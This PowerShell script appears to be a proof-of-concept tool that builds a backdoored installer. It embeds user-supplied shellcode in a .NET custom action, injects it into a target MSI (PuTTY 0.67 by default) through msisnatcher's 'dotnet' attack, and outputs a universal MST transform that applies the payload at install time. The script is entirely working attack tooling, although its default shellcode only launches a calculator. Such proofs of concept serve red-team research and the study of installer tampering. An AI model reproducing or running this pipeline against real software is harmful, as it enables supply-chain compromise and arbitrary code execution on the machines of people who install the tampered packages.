param(
    [string]$Shellcode,
    [string]$TargetMsi,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto"
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x64" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot
$buildDir = Join-Path $pocDir "build"

if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @((Join-Path $baseDir $Shellcode), (Join-Path $pocDir $Shellcode))
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

if (-not $TargetMsi) {
    $TargetMsi = Join-Path $baseDir "target\putty-0.67-installer.msi"
}

if (-not (Test-Path $TargetMsi)) {
    Write-Error "Target MSI not found: $TargetMsi - Run install.ps1 or target\download.ps1 first to download target MSI installers."
    exit 1
}

$loader    = Join-Path $baseDir "loader\generateLoader.py"
$makesfxca = Join-Path $baseDir "tools\wix\MakeSfxCA.exe"
$refDll    = Join-Path $baseDir "tools\wix\Microsoft.Deployment.WindowsInstaller.dll"
$sfxcaDll  = Join-Path $baseDir "tools\wix\$Arch\sfxca.dll"
$snatcher  = Join-Path $baseDir "tools\MSISnatcher\msisnatcher.py"
$torch     = Join-Path $baseDir "tools\wix\torch.exe"
$universal = Join-Path $baseDir "tools\universal-mst\makeItUniversal.py"
$python    = "uv"

$managedDll    = Join-Path $buildDir "CustomAction.dll"
$nativeDll     = Join-Path $buildDir "CustomAction.CA.dll"
$originalMsi   = Join-Path $buildDir "original.msi"
$backdooredMsi = Join-Path $buildDir "backdoored.msi"
$mstOut        = Join-Path $buildDir "transform.mst"

Write-Host "`n[+] Shellcode  : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Target MSI : $TargetMsi" -ForegroundColor Cyan

# Step 1: Build managed .NET CustomAction DLL
Write-Host "`n[+] Step 1: Building .NET CustomAction DLL..." -ForegroundColor Green
& $python run --project (Split-Path $loader) $loader $Shellcode -o $managedDll -c $Arch -dv v2 -t createthread -M -m RunAction

# Step 2: Wrap into native DLL with MakeSfxCA
Write-Host "`n[+] Step 2: Wrapping with MakeSfxCA..." -ForegroundColor Green
$configFile = "$managedDll.config"
Set-Content -Path $configFile -Value @'
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <startup useLegacyV2RuntimeActivationPolicy="true">
    <supportedRuntime version="v4.0"/>
  </startup>
</configuration>
'@ -Encoding UTF8
& $makesfxca $nativeDll $sfxcaDll $managedDll $configFile $refDll
if (-not (Test-Path $nativeDll)) {
    Write-Error "MakeSfxCA failed."
    exit 1
}

# Step 3: Copy target MSI
Write-Host "`n[+] Step 3: Copying target MSI..." -ForegroundColor Green
Copy-Item $TargetMsi $originalMsi -Force

# Step 4: Backdoor with msisnatcher dotnet mode
Write-Host "`n[+] Step 4: Backdooring MSI with 'dotnet' attack..." -ForegroundColor Green
& $python run --project (Split-Path $snatcher) $snatcher -i $originalMsi dotnet -1 $nativeDll -2 RunAction $backdooredMsi
if (-not (Test-Path $backdooredMsi)) {
    Write-Error "msisnatcher failed."
    exit 1
}

# Step 5: Generate MST
Write-Host "`n[+] Step 5: Generating MST transform..." -ForegroundColor Green
& $torch $originalMsi $backdooredMsi -out $mstOut
if (-not (Test-Path $mstOut)) {
    Write-Error "torch.exe failed."
    exit 1
}

Remove-Item $managedDll -Force -ErrorAction SilentlyContinue
Remove-Item $configFile -Force -ErrorAction SilentlyContinue
Remove-Item $backdooredMsi -Force -ErrorAction SilentlyContinue

# Step 6: Make MST universal
Write-Host "`n[+] Step 6: Patching MST to be universal..." -ForegroundColor Green
& $python run --project (Split-Path $universal) $universal $mstOut $mstOut

Write-Host "`n[+] Done!" -ForegroundColor Green
Write-Host "    Original MSI : $originalMsi" -ForegroundColor Yellow
Write-Host "    Transform    : $mstOut" -ForegroundColor Yellow
